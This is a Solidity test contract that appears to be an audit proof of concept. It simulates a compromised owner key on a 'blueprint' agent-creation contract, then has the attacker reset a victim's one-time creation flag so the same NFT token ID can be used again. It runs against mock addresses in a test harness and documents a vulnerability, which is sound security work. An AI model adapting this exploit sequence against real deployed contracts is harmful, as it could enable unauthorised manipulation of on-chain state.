// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_432_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PROJ1 = bytes32(uint256(1));
    bytes32 constant PROJ2 = bytes32(uint256(2));

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
        address[] memory wl = new address[](1);
        wl[0] = victim;
        blueprint.setWhitelistAddresses(wl);
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(PROJ1, "proposal1", address(0), "url", TOKEN_ID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        // Simulate compromised owner key: transfer ownership to attacker
        blueprint.transferOwnership(attacker);

        // Attacker clears victim's one-time creation flags
        vm.prank(attacker);
        blueprint.resetAgentCreationStatus(victim, TOKEN_ID);

        // Victim replays agent creation with the same NFT tokenId
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithWhitelistUsers(PROJ2, "proposal2", address(0), "url", TOKEN_ID);
        assertTrue(reqId != bytes32(0), "replay failed");
    }
}
